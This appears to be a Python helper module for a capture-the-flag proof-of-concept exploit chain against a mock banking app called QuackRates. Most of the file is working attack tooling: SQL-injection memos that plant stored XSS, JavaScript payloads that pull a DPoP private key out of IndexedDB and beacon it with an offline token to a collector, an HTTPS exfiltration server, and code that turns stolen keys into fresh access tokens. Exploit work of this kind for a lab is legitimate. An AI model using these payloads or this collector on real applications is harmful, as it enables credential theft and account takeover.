"""Shared helpers for the full-chain PoC and the live integration tests.

Everything here is pure client-side attacker tooling (stdlib + httpx + PyJWT +
cryptography). It deliberately imports NOTHING from the service trees — the
full chain is proven over real HTTP only (P2 reconciliation note: both services
use a package named ``app``, so cross-imports are forbidden).

The DPoP proof construction mirrors, byte-for-byte, what
``quackrates/provision.py`` (Python) and ``quackrates/page/app.js`` (browser)
do — ES256 with raw r||s signatures (what PyJWT emits), RFC 7638 thumbprints
over the canonical ``{"crv","kty","x","y"}`` JSON, base64url unpadded:

  * :func:`generate_dpop_key`   <- provision.generate_dpop_key
  * :func:`build_dpop_proof`    <- provision.build_dpop_proof
  * :func:`jwk_thumbprint`      <- resource_server/app/auth.py jwk_thumbprint

TLS: every request uses ``verify=False`` by default. The instance is fronted by
Caddy's internal CA; the local PoC/test process does not trust it. The security
properties under test are DPoP key-bound possession and token authenticity —
NOT channel TLS — so verification off does not weaken any assertion. Set
``POC_TLS_VERIFY=1`` if you installed the Caddy CA into the trust store.

Environment (all with pinned defaults from the frozen contract):

  APP_BASE               https://app.ctf.quack
  FLAG_BASE              https://flag.ctf.quack
  TEAM_ACCT              TEAM-ACCT            (the team's USD account)
  POC_CLIENT_ID          quackrates
  POC_ISSUER             https://app.ctf.quack/realms/ctf
  POC_EXPECTED_SUB       11111111-1111-4111-8111-111111111111
  POC_EXPECTED_AUD       ctf-api
  POC_TLS_VERIFY         0 (verify=False) unless 1/true/yes
"""
from __future__ import annotations

import base64
import datetime as _dt
import hashlib
import http.server
import json
import os
import queue
import socket
import ssl
import tempfile
import threading
import time
import unicodedata
import uuid
from decimal import Decimal
from pathlib import Path
from urllib.parse import parse_qs, urlparse

import httpx
import jwt
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec, rsa
from cryptography.x509.oid import NameOID

# ---------------------------------------------------------------------------
# configuration
# ---------------------------------------------------------------------------
def env(name: str, default: str) -> str:
    return (os.environ.get(name) or default).strip().rstrip("/")


APP_BASE = env("APP_BASE", "https://app.ctf.quack")
FLAG_BASE = env("FLAG_BASE", "https://flag.ctf.quack")
TEAM_ACCT = env("TEAM_ACCT", "TEAM-ACCT")
CLIENT_ID = env("POC_CLIENT_ID", "quackrates")
ISSUER = env("POC_ISSUER", "https://app.ctf.quack/realms/ctf")
EXPECTED_SUB = env("POC_EXPECTED_SUB", "11111111-1111-4111-8111-111111111111")
EXPECTED_AUD = env("POC_EXPECTED_AUD", "ctf-api")
#: Expected flag string. Defaults to the frozen-contract DEFAULT_FLAG
#: (resource_server/app/config.py), single closing brace — the PoC's EXIF
#: readback is asserted against this so a brace/encoding regression fails loud.
#: Override with POC_EXPECTED_FLAG when the instance runs a custom FLAG.
EXPECTED_FLAG = os.environ.get("POC_EXPECTED_FLAG",
                               "CTF{d3sync_sql1_st0r3d_xss_dp0p_pwn}")
RESERVE_CCY = "XDR"
TOKEN_ENDPOINT = env("POC_TOKEN_ENDPOINT",
                     f"{APP_BASE}/realms/ctf/protocol/openid-connect/token")
TLS_VERIFY = env("POC_TLS_VERIFY", "0").lower() in ("1", "true", "yes")


def make_client(timeout: float = 15.0) -> httpx.Client:
    """httpx client honouring the internal-CA policy documented above."""
    return httpx.Client(verify=TLS_VERIFY, timeout=timeout,
                        headers={"User-Agent": "quackrates-poc/1.0"})


def normalize_htu(url: str) -> str:
    """Client-side mirror of resource_server/app/urls.py public_url(): strip
    query/fragment and a default port for the scheme so the signed htu matches
    the server's reconstruction."""
    url = url.split("#", 1)[0].split("?", 1)[0]
    parsed = urlparse(url)
    if not parsed.scheme or not parsed.hostname:
        return url
    netloc = parsed.hostname
    default_port = (parsed.scheme == "https" and parsed.port == 443) or \
                   (parsed.scheme == "http" and parsed.port == 80)
    if parsed.port and not default_port:
        netloc = f"{netloc}:{parsed.port}"
    path = parsed.path or "/"
    return f"{parsed.scheme}://{netloc}{path}"


# ---------------------------------------------------------------------------
# base64url / DPoP primitives  (mirror of provision.py + dpop.py — see header)
# ---------------------------------------------------------------------------
def b64u_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def b64u_decode(value: str) -> bytes:
    pad = "=" * (-len(value) % 4)
    return base64.urlsafe_b64decode(value + pad)


_THUMBPRINT_MEMBERS = {
    "EC": ("crv", "kty", "x", "y"),
    "RSA": ("e", "kty", "n"),
    "OKP": ("crv", "kty", "x"),
}


def jwk_thumbprint(jwk: dict) -> str:
    """RFC 7638 §3.2 thumbprint: SHA-256 over the canonical sorted-key JSON of
    the required members, base64url-unpadded. == access-token cnf.jkt."""
    members = _THUMBPRINT_MEMBERS.get(jwk.get("kty"))
    if members is None:
        raise ValueError(f"unsupported jwk kty {jwk.get('kty')!r}")
    canonical = {m: jwk[m] for m in sorted(members)}
    canon = json.dumps(canonical, separators=(",", ":"), sort_keys=True)
    return b64u_encode(hashlib.sha256(canon.encode("ascii")).digest())


def access_token_hash_b64u(access_token: str) -> str:
    """ath = b64u(sha256(ascii(access_token))) — RFC 9449 §4.3."""
    return b64u_encode(hashlib.sha256(access_token.encode("ascii")).digest())


PUBLIC_JWK_MEMBERS = ("kty", "crv", "x", "y")


def public_members(jwk: dict) -> dict:
    """Public-only view, exact member set (proof header must carry no private
    member — RS rejects d/p/q/qi/dp/dq/k)."""
    return {m: jwk[m] for m in PUBLIC_JWK_MEMBERS}


def generate_dpop_key() -> tuple[EllipticCurvePrivateKeyTypes, dict, dict]:
    """(private key object, public JWK, private JWK {kty,crv,x,y,d}) — mirror
    of quackrates/provision.py generate_dpop_key."""
    private_key = ec.generate_private_key(ec.SECP256R1())
    numbers = private_key.private_numbers()
    pub = numbers.public_numbers
    public_jwk = {
        "kty": "EC",
        "crv": "P-256",
        "x": b64u_encode(pub.x.to_bytes(32, "big")),
        "y": b64u_encode(pub.y.to_bytes(32, "big")),
    }
    private_jwk = dict(public_jwk,
                       d=b64u_encode(numbers.private_value.to_bytes(32, "big")))
    return private_key, public_jwk, private_jwk


def private_jwk_to_key(private_jwk: dict) -> EllipticCurvePrivateKeyTypes:
    """Rebuild a P-256 key object from a stolen {kty,crv,x,y,d} JWK (the exact
    inverse of what WebCrypto importKey does in the browser)."""
    if private_jwk.get("kty") != "EC" or private_jwk.get("crv") != "P-256":
        raise ValueError("stolen key is not an EC P-256 JWK")
    x = int.from_bytes(b64u_decode(private_jwk["x"]), "big")
    y = int.from_bytes(b64u_decode(private_jwk["y"]), "big")
    d = int.from_bytes(b64u_decode(private_jwk["d"]), "big")
    pub = ec.EllipticCurvePublicNumbers(x, y, ec.SECP256R1())
    return ec.EllipticCurvePrivateNumbers(d, pub).private_key()


def build_dpop_proof(private_key: EllipticCurvePrivateKeyTypes, public_jwk: dict,
                     htm: str, htu: str, nonce: str | None = None,
                     ath: str | None = None) -> str:
    """RFC 9449 §4.2 proof JWT; fresh jti every call (RS replay cache),
    PyJWT ES256 emits raw r||s — the JWS format. Mirror of provision.py."""
    claims: dict = {
        "jti": str(uuid.uuid4()),
        "htm": htm,
        "htu": normalize_htu(htu),
        "iat": int(time.time()),
    }
    if nonce:
        claims["nonce"] = nonce
    if ath:
        claims["ath"] = ath
    return jwt.encode(claims, private_key, algorithm="ES256",
                      headers={"typ": "dpop+jwt", "alg": "ES256",
                               "jwk": public_members(public_jwk)})


# ---------------------------------------------------------------------------
# rogue access tokens (negative controls) — self-forged, must ALWAYS be
# rejected by the resource server's REAL JWKS-backed TokenVerifier wiring
# ---------------------------------------------------------------------------
def forge_rogue_rsa_token(cnf_jkt: str, *, sub: str | None = None,
                          aud: str | None = None,
                          issuer: str | None = None) -> tuple[str, object]:
    """RS256 access token signed by a locally generated, Keycloak-unknown RSA
    key, with a self-chosen cnf.jkt. Perfectly well-formed claims otherwise:
    only the SIGNATURE is outside the issuer's JWKS. Returns (token, key)."""
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    now = int(time.time())
    claims = {
        "iss": issuer or ISSUER,
        "aud": aud or EXPECTED_AUD,
        "sub": sub or EXPECTED_SUB,          # exact pinned principal
        "iat": now,
        "exp": now + 300,
        "jti": str(uuid.uuid4()),
        "typ": "Bearer",
        "azp": CLIENT_ID,
        "cnf": {"jkt": cnf_jkt},             # attacker-chosen key binding
    }
    token = jwt.encode(claims, key, algorithm="RS256",
                       headers={"kid": "poc-rogue-kid", "typ": "JWT"})
    return token, key


def dpop_headers(private_key, public_jwk: dict, method: str, url: str,
                 access_token: str | None = None,
                 nonce: str | None = None) -> dict[str, str]:
    """Authorization + DPoP header pair with a FRESH proof (ath included only
    when an access token is bound, per RFC 9449: auth-server calls carry none)."""
    ath = access_token_hash_b64u(access_token) if access_token else None
    headers = {}
    if access_token:
        headers["Authorization"] = f"DPoP {access_token}"
    headers["DPoP"] = build_dpop_proof(private_key, public_jwk, method, url,
                                       nonce=nonce, ath=ath)
    return headers


def dpop_get(client: httpx.Client, url: str, access_token: str,
             private_key, public_jwk: dict) -> httpx.Response:
    """GET with DPoP proof + ath; on the RS's first-call ``use_dpop_nonce``
    challenge, retry ONCE with a brand-new proof carrying the challenged
    nonce (mirrors the browser loop in page/app.js). Final response returned."""
    resp = client.get(url, headers=dpop_headers(private_key, public_jwk,
                                                "GET", url, access_token))
    nonce = challenge_nonce(resp)
    if resp.status_code == 401 and nonce:
        resp = client.get(url, headers=dpop_headers(private_key, public_jwk,
                                                    "GET", url, access_token,
                                                    nonce=nonce))
    return resp


def challenge_nonce(resp: httpx.Response) -> str | None:
    """DPoP-Nonce response header (RFC 9449 §7) or the WWW-Authenticate form."""
    nonce = resp.headers.get("dpop-nonce")
    if nonce:
        return nonce.strip()
    www = resp.headers.get("www-authenticate") or ""
    for part in www.split(","):
        key, _, value = part.partition("=")
        if key.strip().lower() == "dpop-nonce":
            return value.strip().strip('"')
    return None


def refresh_dpop_token(client: httpx.Client, refresh_token: str,
                       private_key, public_jwk: dict) -> dict:
    """Offline-token -> DPoP-bound access token, exactly the browser's refresh
    (grant_type=refresh_token, client_id=quackrates, proof signed by the
    STOLEN key, htm=POST, htu=public token endpoint, NO ath). Keycloak 26.8
    issues no DPoP nonce; one defensive retry per the RFC anyway."""
    data = {"grant_type": "refresh_token", "client_id": CLIENT_ID,
            "refresh_token": refresh_token}
    resp = client.post(TOKEN_ENDPOINT, data=data,
                       headers=dpop_headers(private_key, public_jwk,
                                            "POST", TOKEN_ENDPOINT))
    nonce = challenge_nonce(resp)
    if resp.status_code in (400, 401) and nonce:
        resp = client.post(TOKEN_ENDPOINT, data=data,
                           headers=dpop_headers(private_key, public_jwk,
                                                "POST", TOKEN_ENDPOINT,
                                                nonce=nonce))
    if resp.status_code != 200:
        raise RuntimeError(f"refresh_token grant failed: HTTP {resp.status_code} "
                           f"{resp.text[:300]} — stolen offline token or stolen "
                           "key rejected?")
    return resp.json()


# ---------------------------------------------------------------------------
# settlement file + payload MEMO (frozen contract ADR-0001/0006 constraints)
# ---------------------------------------------------------------------------
MAX_MEMO_CHARS = 256

#: The approved reference proof payload (frozen contract §Reserve annotation
#: sink). Produces annotation  <svg onload=alert(1)>  — proves the SQLi but
#: cannot exfiltrate; the PoC's real payload is build_exfil_memo().
REFERENCE_ALERT_MEMO = ("' union select 1,concat(chr(60),"
                        "'svg onload=alert(1)',chr(62))--")


def validate_memo(memo: str) -> None:
    """Client-side pre-flight of the phase-1 MEMO rules + the two operational
    constraints from the P2 reconciliation notes: no ``|`` (file delimiter)
    and no literal ``%`` (breaks psycopg param parsing next to
    ``%(movement_id)s``, which would roll the annotation txn back)."""
    problems = []
    if len(memo) > MAX_MEMO_CHARS:
        problems.append(f"len {len(memo)} > {MAX_MEMO_CHARS}")
    for ch in ("<", ">", "|", "%"):
        if ch in memo:
            problems.append(f"contains {ch!r}")
    if any(unicodedata.category(c)[0] == "C" for c in memo):
        problems.append("contains control character")
    if problems:
        raise ValueError("payload MEMO invalid: " + ", ".join(problems))


def build_exfil_memo(collector_base: str) -> str:
    """STAGE B of the credential exfil (post-IndexedDB desk-key migration).

    The desk client now keeps its DPoP private key in IndexedDB (db
    "quackrates-dpop", store "keys", id "desk" -> {privateKey, publicJwk}),
    extractable:true, and removes it from localStorage at boot. Reading
    localStorage.getItem("key") therefore yields null; the key must be
    exported from IndexedDB with crypto.subtle.exportKey("jwk", ...) instead.
    openKey/get/exportKey are ASYNC, and a single 256-char MEMO cannot carry
    the whole IDB read + export + beacon, so the theft is split across TWO
    reserve-annotated feed rows that co-operate through a window global:

      STAGE A (build_key_store_memo) stashes the desk CryptoKey:
        <img src=x onerror='indexedDB.open("quackrates-dpop").onsuccess=
            function(e){e=e.target.result.transaction("keys").objectStore
            ("keys").get("desk");e.onsuccess=function(){p=e.result.privateKey}}'>
      STAGE B (this memo) exports it and beacons the loot:
        <img src=x onerror='(async function(){j=await crypto.subtle
            .exportKey("jwk",p);new Image().src="//COLLECTOR?d="+JSON
            .stringify(j)+"&t="+localStorage.getItem("offline_token")})()'>

    The feed re-renders every ~4s (innerHTML), so both onerror handlers fire
    again each poll: whichever order the two rows land in, one cycle after
    stage A has set `p`, stage B beacons {d=<private JWK JSON>, t=<offline
    token>} to the collector. The beacon URL is protocol-relative (the desk
    page and the collector are both HTTPS), which keeps stage B inside the
    256-char MEMO budget. The JWK JSON is URL-safe apart from chars the URL
    parser percent-encodes itself, so no encodeURIComponent — and no literal
    % — is needed; the offline_token JWT is already URL-safe and rides raw.
    exportKey also emits key_ops/ext; consumers keep the five JWK members
    (see poc_full_chain.link5_exfil).

    Like the pre-migration payload: no literal < or > (chr(60)/chr(62),
    attribute quotes as chr(39)), no | and no % anywhere, single line,
    <=256 chars, and double-quoted JS string literals only so the JS survives
    inside one single-quoted SQL literal with zero quote escaping. Execution
    vector stays <img src=x onerror=...>: unlike <svg onload=...> it fires
    reliably on innerHTML insertion — the correct vector for the live feed.
    """
    return _annotation_memo(
        '(async function(){j=await crypto.subtle.exportKey("jwk",p);'
        'new Image().src="' + collector_base.rstrip("/").removeprefix("https:")
        + '?d="+JSON.stringify(j)+"&t="+localStorage.getItem("offline_token")})()')


#: Stage A JS: read {privateKey, publicJwk} out of the desk's IndexedDB vault
#: and stash the CryptoKey on the global `p` for stage B. Chromium does NOT
#: make IDBRequest thenable, so the async flow is expressed with explicit
#: onsuccess callbacks (still fully asynchronous); reusing the event binding
#: `e` for the get request and stashing privateKey (not the record) keeps
#: both stages inside the 256-char MEMO budget.
IDB_KEY_STORE_JS = ('indexedDB.open("quackrates-dpop").onsuccess=function(e){'
                    'e=e.target.result.transaction("keys").objectStore'
                    '("keys").get("desk");e.onsuccess=function()'
                    '{p=e.result.privateKey}}')


def build_key_store_memo() -> str:
    """STAGE A MEMO: annotation stashes the IndexedDB desk key on `p`."""
    return _annotation_memo(IDB_KEY_STORE_JS)


def _annotation_memo(js: str) -> str:
    """Wrap one double-quoted-only JS snippet into the img-onerror SQLi MEMO
    established in ADR-0006 (concat/chr vector, trailing -- comment)."""
    memo = ("' union select 1,concat(chr(60),'img src=x onerror=',chr(39),'"
            + js + "',chr(39),chr(62))--")
    validate_memo(memo)
    return memo


def resulting_annotation(memo: str) -> str:
    """What the injected row's annotation column will hold (documentation +
    PoC logging): evaluates chr()/concat() and strips the SQL wrapper."""
    if "'img src=x onerror=',chr(39),'" in memo:        # exfil payload
        js = memo.split("'img src=x onerror=',chr(39),'", 1)[1].rsplit("',chr(39)", 1)[0]
        return "<img src=x onerror='" + js + "'>"
    if memo == REFERENCE_ALERT_MEMO:
        return "<svg onload=alert(1)>"
    raise ValueError("unknown payload memo")


def build_settlement_file(*, originator: str, currency: str, file_date: str,
                          lines: list[tuple[str, str, str, str, str]]) -> bytes:
    """Assemble H|/L|.../T| records. lines = (DEBIT, CREDIT, AMT, CUR, MEMO)
    with RAW AMT text. Control totals are computed over the RAW AMT values
    (phase-1 checks them against the sum of the raw L lines)."""
    out = [f"H|{originator}|{currency}|{file_date}"]
    total = Decimal(0)
    for debit, credit, amt_raw, line_cur, memo in lines:
        validate_memo(memo)
        total += Decimal(amt_raw)
        out.append(f"L|{debit}|{credit}|{amt_raw}|{line_cur}|{memo}")
    out.append(f"T|{len(lines)}|{total}")
    return ("\n".join(out) + "\n").encode("utf-8")


# ---------------------------------------------------------------------------
# HTTPS exfil collector (self-signed; the driver Chromium runs
# --ignore-certificate-errors per the frozen contract, so it accepts this).
# ---------------------------------------------------------------------------
_1PX_GIF = bytes.fromhex(
    "47494638396101000100800000000000ffffff21f90401000000002c00000000"
    "010001000002024401003b")


def _make_self_signed_cert(dirpath: Path, host_hint: str | None) -> tuple[str, str]:
    key = ec.generate_private_key(ec.SECP256R1())
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME,
                                         "quackrates-exfil-collector")])
    now = _dt.datetime.now(_dt.timezone.utc)
    sans: list[x509.GeneralName] = [x509.DNSName("localhost"),
                                    x509.DNSName("exfil.ctf.quack")]
    if host_hint:
        try:
            sans.insert(0, x509.IPAddress(__import__("ipaddress")
                                          .ip_address(host_hint)))
        except ValueError:
            sans.insert(0, x509.DNSName(host_hint))
    cert = (x509.CertificateBuilder()
            .subject_name(name).issuer_name(name)
            .public_key(key.public_key())
            .serial_number(0x1337)
            .not_valid_before(now - _dt.timedelta(days=1))
            .not_valid_after(now + _dt.timedelta(days=3650))
            .add_extension(x509.SubjectAlternativeName(sans), critical=False)
            .sign(key, hashes.SHA256()))
    cert_path = dirpath / "collector-cert.pem"
    key_path = dirpath / "collector-key.pem"
    cert_path.write_bytes(cert.public_bytes(serialization.Encoding.PEM))
    key_path.write_bytes(key.private_bytes(
        serialization.Encoding.PEM,
        serialization.PrivateFormat.TraditionalOpenSSL,
        serialization.NoEncryption()))
    return str(cert_path), str(key_path)


class _CollectorHandler(http.server.BaseHTTPRequestHandler):
    collector: "ExfilCollector"  # set on the class by ExfilCollector.start()

    def _record(self, query: str, body: str) -> None:
        params = {k: v[-1] for k, v in parse_qs(query or "", keep_blank_values=True).items()}
        if body:
            params.update({k: v[-1] for k, v in
                           parse_qs(body, keep_blank_values=True).items()})
        if "d" in params or "t" in params:
            self.collector.material.put(params)
        else:
            self.collector.pings.put({"remote": self.client_address[0],
                                      "path": self.path})

    def do_GET(self) -> None:  # noqa: N802 (stdlib API)
        parsed = urlparse(self.path)
        self._record(parsed.query, "")
        self.send_response(200)
        self.send_header("Content-Type", "image/gif")
        self.send_header("Content-Length", str(len(_1PX_GIF)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(_1PX_GIF)

    def do_POST(self) -> None:  # noqa: N802
        parsed = urlparse(self.path)
        length = int(self.headers.get("content-length") or 0)
        self._record(parsed.query, self.rfile.read(length).decode("utf-8", "replace")
                     if length else "")
        self.send_response(204)
        self.end_headers()

    def log_message(self, fmt: str, *args) -> None:  # quiet unless verbose
        if self.collector.verbose:
            print(f"[collector] {self.address_string()}: {fmt % args}", flush=True)


class ExfilCollector:
    """Threaded HTTPS server capturing the XSS exfil query params:
    ``?d=<urlencoded private JWK>&t=<offline_token>`` (GET, via new Image(),
    and POST both accepted). Binds 0.0.0.0 by default so the container's
    browser can reach it across the container network."""

    def __init__(self, bind: str = "0.0.0.0", port: int = 8443,
                 url_hint: str | None = None, verbose: bool = False) -> None:
        self.verbose = verbose
        self.material: queue.Queue[dict] = queue.Queue()
        self.pings: queue.Queue[dict] = queue.Queue()
        self._tmp = tempfile.TemporaryDirectory(prefix="poc-collector-")
        host_hint = urlparse(url_hint).hostname if url_hint else None
        cert, key = _make_self_signed_cert(Path(self._tmp.name), host_hint)
        self._server = http.server.ThreadingHTTPServer((bind, port),
                                                       _CollectorHandler)
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(cert, key)
        self._server.socket = ctx.wrap_socket(self._server.socket,
                                              server_side=True)
        self._thread: threading.Thread | None = None

    @property
    def port(self) -> int:
        return int(self._server.server_address[1])

    def start(self) -> "ExfilCollector":
        _CollectorHandler.collector = self
        self._thread = threading.Thread(target=self._server.serve_forever,
                                        daemon=True, name="exfil-collector")
        self._thread.start()
        return self

    def wait(self, timeout: float) -> dict:
        """Blocked exfil material {'d': jwk-json-string, 't': token}. Raises
        TimeoutError with actionable diagnostics — that is link 5 breaking."""
        try:
            raw = self.material.get(timeout=timeout)
        except queue.Empty as exc:
            pings = []
            while not self.pings.empty():
                pings.append(self.pings.get())
            raise TimeoutError(
                f"no exfil within {timeout:.0f}s. Checklist: (a) is the "
                "QuackRates Playwright driver up and the page polling /feed "
                "(~4s interval)? (b) is the collector URL reachable FROM THE "
                "CONTAINER's browser — POC_COLLECTOR_URL must be an HTTPS "
                "endpoint the container can route to (host gateway IP on the "
                "podman network), NOT 127.0.0.1; (c) collector log pings: "
                f"{pings or 'none — the payload never fired or was unroutable'}"
            ) from exc
        return raw

    def stop(self) -> None:
        try:
            self._server.shutdown()
            self._server.server_close()
        finally:
            if self._thread:
                self._thread.join(timeout=5)
            self._tmp.cleanup()


# ---------------------------------------------------------------------------
# JPEG EXIF ImageDescription extractor (stdlib-only; flaggen.py writes the
# flag into EXIF tag 0x010E). Falls back to nothing — caller decides.
# ---------------------------------------------------------------------------
def extract_exif_image_description(jpeg: bytes) -> str | None:
    i = jpeg.find(b"Exif\x00\x00")
    if i < 0:
        return None
    tiff = jpeg[i + 6:]

    def u16(off: int) -> int:
        return int.from_bytes(tiff[off:off + 2], endian)

    def u32(off: int) -> int:
        return int.from_bytes(tiff[off:off + 4], endian)

    if tiff[:2] == b"II":
        endian: str = "little"
    elif tiff[:2] == b"MM":
        endian = "big"
    else:
        return None
    if u16(2) not in (42, 43):
        return None
    ifd0 = u32(4)
    if ifd0 + 2 > len(tiff):
        return None
    for k in range(u16(ifd0)):
        ent = ifd0 + 2 + 12 * k
        if ent + 12 > len(tiff):
            break
        if u16(ent) == 0x010E and u16(ent + 2) == 2:  # ImageDescription ASCII
            count = u32(ent + 4)
            if count <= 4:
                raw = tiff[ent + 8: ent + 8 + count]
            else:
                off = u32(ent + 8)
                raw = tiff[off: off + count]
            return raw.rstrip(b"\x00").decode("utf-8", "replace") or None
    return None


# ---------------------------------------------------------------------------
# instance probing (used to SKIP cleanly when no live container is up)
# ---------------------------------------------------------------------------
def probe_instance(client: httpx.Client) -> str | None:
    """None when both origins answer liveness; otherwise a skip-able reason."""
    # App origin: ledger health is a normal 200. Flag origin DELIBERATELY serves
    # only /flag (everything else 404, pin C5), and /flag with no DPoP proof
    # answers 401 — that 401 is precisely the "reachable + guarding" signal.
    try:
        resp = client.get(f"{APP_BASE}/v1/health", timeout=4.0)
    except Exception as exc:
        return (f"live instance not reachable (ledger via app origin at "
                f"{APP_BASE}/v1/health): {exc.__class__.__name__}: {exc}")
    if resp.status_code != 200:
        return (f"live instance unhealthy (ledger via app origin): "
                f"HTTP {resp.status_code}")
    try:
        resp = client.get(f"{FLAG_BASE}/flag", timeout=4.0)
    except Exception as exc:
        return (f"live instance not reachable (flag origin at "
                f"{FLAG_BASE}/flag): {exc.__class__.__name__}: {exc}")
    if resp.status_code != 401:
        return (f"flag origin not guarding as expected ({FLAG_BASE}/flag): "
                f"HTTP {resp.status_code} (expected 401 DPoP challenge)")
    return None


def local_ip_hint() -> str:
    """Best-effort primary local IP — printed as the default suggestion for
    POC_COLLECTOR_URL (the container reaches the host via this address on the
    default podman network)."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("10.255.255.255", 1))
        return s.getsockname()[0]
    except OSError:
        return "127.0.0.1"
    finally:
        s.close()
